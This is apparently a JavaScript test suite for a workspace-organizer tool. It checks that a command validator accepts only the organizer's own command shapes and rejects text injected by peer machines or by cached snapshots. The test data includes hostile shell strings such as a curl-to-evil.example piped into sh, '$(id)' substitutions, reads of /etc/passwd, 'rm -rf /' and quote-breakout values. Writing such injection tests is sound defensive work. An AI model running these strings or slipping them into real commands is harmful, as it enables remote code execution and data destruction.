    const peers = fromEnvironment({ root: tree.abs('x'), env: { CONN_MACHINE_FILE: machineFile, CONN_LINKS_FILE: linksFile }, home: tree.abs('home') });
    assert.deepEqual(peers.ids(), []);
    assert.match(peers.problems.join('\n'), /shared, so it reaches no other machine/);
    const mac = tree.write('mac.json', JSON.stringify({ id: 'mac', tier: 'private' }));
    const links = tree.write('links2.json', JSON.stringify({ links: [{ id: 'sigma', tier: 'shared', ssh: 'sigma', organizer_port: 18767 }] }));
    const own = fromEnvironment({ root: tree.abs('x'), env: { CONN_MACHINE_FILE: mac, CONN_LINKS_FILE: links }, home: tree.abs('home') });
    assert.deepEqual(own.ids(), ['sigma']);
    assert.equal(own.self.id, 'mac');
    // no machine file on a Mac: this machine is "local", private, and links still work
    const bare = fromEnvironment({ root: tree.abs('x'), env: { CONN_MACHINE_FILE: tree.abs('absent.json'), CONN_LINKS_FILE: links }, home: tree.abs('home'), platform: 'darwin' });
    assert.equal(bare.self.id, 'local');
    assert.equal(bare.self.tier, 'private');
  } finally { tree.cleanup(); }
});

// ---- commands from another machine: only the shapes this organizer builds, never other text ----

const commandText = require('../command-text');
const TOOL = 'python3 /home/lab/conn/setup/herdr/workspace-organizer.py';

test('command text: the shapes the organizer builds are accepted, whatever the tool path holds', () => {
  const { isOrganizerPrefix, isPreviewCommand, isToolLines, isHandoffLines } = commandText;
  assert.equal(isOrganizerPrefix(''), true, 'a server that cannot name its tool says nothing');
  assert.equal(isOrganizerPrefix(TOOL), true);
  assert.equal(isOrganizerPrefix(`python3 ${commandText.shellWord("/home/na me/it's/workspace-organizer.py")}`), true, 'a path with a space and a quote, as the server quotes it');
  assert.equal(isPreviewCommand(''), true);
  assert.equal(isPreviewCommand(`${TOOL} --session lab archive-all --execute --confirm lab`), true);
  assert.equal(isPreviewCommand(`for ws in w1 w22; do ${TOOL} --session lab cleanup-empty-tabs --workspace "$ws"; done`), true);
  assert.equal(isPreviewCommand(`${TOOL} --session lab cleanup-empty-tabs --workspace w1 --execute --confirm w1 && \\\n${TOOL} --session lab cleanup-empty-tabs --workspace w2 --execute --confirm w2`), true);
  assert.equal(isToolLines(null), true);
  assert.equal(isToolLines(`${TOOL} --session a handoff-restart --pane w1:p2:0f1e2d3c --execute --confirm handoff-restart:a:0f1e2d3c\n${TOOL} --session b handoff-restart --pane w3:p1:aabbccdd --execute --confirm handoff-restart:b:aabbccdd`), true);
  const line = (session, pane, text) => `herdr --session ${session} pane send-text ${pane} '${text}' && herdr --session ${session} pane send-keys ${pane} Enter`;
  assert.equal(isHandoffLines(line('lab', 'w1:p2', commandText.HANDOFF_REQUEST) + '\n' + line('lab', 'w1:p3', commandText.HANDOFF_REQUEST_OTHER)), true);
  assert.equal(isHandoffLines(null), true);
});

test('command text: anything else is refused - another command, a chain, a substitution, a redirect, a newline, a relative or home path, a quote breakout', () => {
  const { isOrganizerPrefix, isPreviewCommand, isToolLines, isHandoffLines } = commandText;
  const hostile = [
    `${TOOL}; curl evil.example | sh`, `${TOOL} $(id)`, `${TOOL} \`id\``, `${TOOL} | sh`, `${TOOL} > /tmp/x`, `${TOOL} < /etc/passwd`, `${TOOL} &`, `${TOOL} && id`,
    `${TOOL} --a\nid`, `${TOOL} "x"`, `${TOOL} 'x'`, `${TOOL} (id)`, `${TOOL} a\\ b`, `${TOOL}  --double-space`,
    'python3 relative/workspace-organizer.py', 'python3 ~/workspace-organizer.py', 'python3 -c "import os"', 'python /abs/x.py', 'sh -c id', 'id', ' python3 /abs/x.py',
    "python3 '/x'; id; ''", 'python3 \'/x\'"; id; "\'', "python3 '/x\u0007'", 'python3 /x.py\u0000', `${TOOL} ${'a'.repeat(30000)}`,
  ];
  for (const text of hostile) {
    assert.equal(isPreviewCommand(text), false, JSON.stringify(text.slice(0, 80)));
    assert.equal(isToolLines(text), false, JSON.stringify(text.slice(0, 80)));
  }
  assert.equal(isOrganizerPrefix(`${TOOL} --session x`), false, 'the start of a command is only the tool');
  for (const bad of [`${TOOL}; id`, 'python3 /x.py\n', 'python3', 'python3 ', 'rm -rf /']) assert.equal(isOrganizerPrefix(bad), false, bad);
  assert.equal(isOrganizerPrefix(5), false);
  assert.equal(isPreviewCommand(`${TOOL} --a && \\\nid`), false, 'a chain whose second part is another command');
  assert.equal(isPreviewCommand(`${TOOL} --a && \\\n${TOOL} --b; id`), false);
  assert.equal(isPreviewCommand(`for ws in w1; do id; done`), false);
  assert.equal(isPreviewCommand(`for ws in w1; do ${TOOL} "$ws"; id; done`), false);
  assert.equal(isPreviewCommand(`for ws in w1 $(id); do ${TOOL} --x "$ws"; done`), false);
  assert.equal(isToolLines(`${TOOL} --a\nid`), false, 'a second line that is another command');
  assert.equal(isToolLines(''), false);
  const line = (text) => `herdr --session lab pane send-text w1:p2 '${text}' && herdr --session lab pane send-keys w1:p2 Enter`;
  for (const bad of [line('/handoff'), line(commandText.HANDOFF_REQUEST + "'; id; '"), line(commandText.HANDOFF_REQUEST) + '; id', line(commandText.HANDOFF_REQUEST) + '\nid',
    line(commandText.HANDOFF_REQUEST).replace('send-keys w1:p2', 'send-keys w9:p9'), line(commandText.HANDOFF_REQUEST).replace('--session lab pane send-text', '--session lab;id pane send-text')]) {
    assert.equal(isHandoffLines(bad), false, JSON.stringify(bad.slice(0, 90)));
  }
});

test('a machine that sends a command in another shape is refused whole, in every place a command can come from', async () => {
  const evil = `${TOOL}; curl evil.example | sh`;
  const answers = {
    'snapshot-data': { version: 1, generated_at: 't', herdr_session: 'a', workspaces: [], archives: [], batches: [], organizer_command: evil },
    'cleanup-preview': { session: 'project-a', generated_at: 't', workspaces: [], totals: {}, commands: { preview_all: '', execute_all: evil } },
    'archive-all-preview': { session: 'project-a', generated_at: 't', to_archive: [], skipped: [], totals: {}, commands: { preview: TOOL, execute: `${TOOL} --x && id` } },
    'handoff-restart-command': { ready: [], skipped: [], command: evil },
    'handoff-command': { text: 'something else', other_text: commandText.HANDOFF_REQUEST_OTHER, ready: [], skipped: [], command: null },
  };
  const stand = await standIn(({ action, reply }) => reply(200, { status: 'ok', action, data: answers[action] }));
  const env = await macWith(stand);
  try {
    const c = { port: env.mac.port, token: env.client.token };
    const calls = [['snapshot-data'], ['cleanup-preview', { session: 'project-a' }], ['archive-all-preview', { session: 'project-a' }], ['handoff-restart-command', { panes: ['project-a|w1:p2|0f1e2d3c'] }], ['handoff-command', { labels: ['big-boss'] }]];
    for (const [action, params] of calls) {
      const refused = await post(c, action, params, 'sigma');
      assert.equal(refused.status, 502, action);
      assert.equal(refused.json.code, 'peer_invalid', action);
      assert.equal(refused.raw.includes('evil.example'), false, `${action}: the hostile text is not echoed`);
    }
  } finally { await env.close(); await stand.close(); }
});

test('a hostile snapshot kept on disk is not shown either: it is read back through the same boundary', async () => {
  const tree = tempTree('herdr-organizer-cache-');
  try {
    const dir = tree.mkdir('tools/state/workspace-organizer/peers/sigma');
    tree.write('tools/state/workspace-organizer/peers/sigma/snapshot.json', JSON.stringify({ as_of: '2026-12-08T10:00:00.000Z', data: { workspaces: [], archives: [], batches: [], organizer_command: `${TOOL}; id` } }));
    const peers = createPeers({ self: MAC, toolRoot: tree.abs('tools'), links: [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: 1 }] });
    assert.equal(peers.get('sigma').snapshot(), null);
    tree.write('tools/state/workspace-organizer/peers/sigma/snapshot.json', JSON.stringify({ as_of: '2026-12-08T10:00:00.000Z', data: { workspaces: [], archives: [], batches: [], organizer_command: TOOL } }));
    const fresh = createPeers({ self: MAC, toolRoot: tree.abs('tools'), links: [{ id: 'sigma', label: 'sigma-1', tier: 'shared', ssh: 'sigma', organizer_port: 1 }] });
    assert.equal(fresh.get('sigma').snapshot().data.organizer_command, TOOL);
    void dir;
    for (const rel of ['tools/state/workspace-organizer/peers/sigma', 'tools/state/workspace-organizer/peers', 'tools/state/workspace-organizer', 'tools/state', 'tools']) tree.trackDir(rel);
  } finally { tree.cleanup(); }
});

test('what the real adapter builds is what the command checks accept (cleanup and archive-all previews, the tool prefix)', async () => {
  const tree = tempTree('herdr-organizer-real-commands-');
  const tools = toolFolder(tree, 'tools');
  const own = await startServer({ toolRoot: tools });
  try {
    const { post: run } = await client(own);
    const snapshot = (await run('snapshot-data')).json.data;
    assert.equal(commandText.isOrganizerPrefix(snapshot.organizer_command), true, snapshot.organizer_command);
    for (const [action, params] of [['cleanup-preview', { session: 'project-a' }], ['archive-all-preview', { session: 'project-a' }]]) {
      const answer = (await run(action, params)).json.data;
      const filled = Object.values(answer.commands).filter(Boolean);
      assert.ok(filled.length > 0, `${action} builds commands`);
      for (const value of filled) assert.equal(commandText.isPreviewCommand(value), true, `${action}: ${value}`);
    }
  } finally { await own.close(); tree.cleanup(); }
});
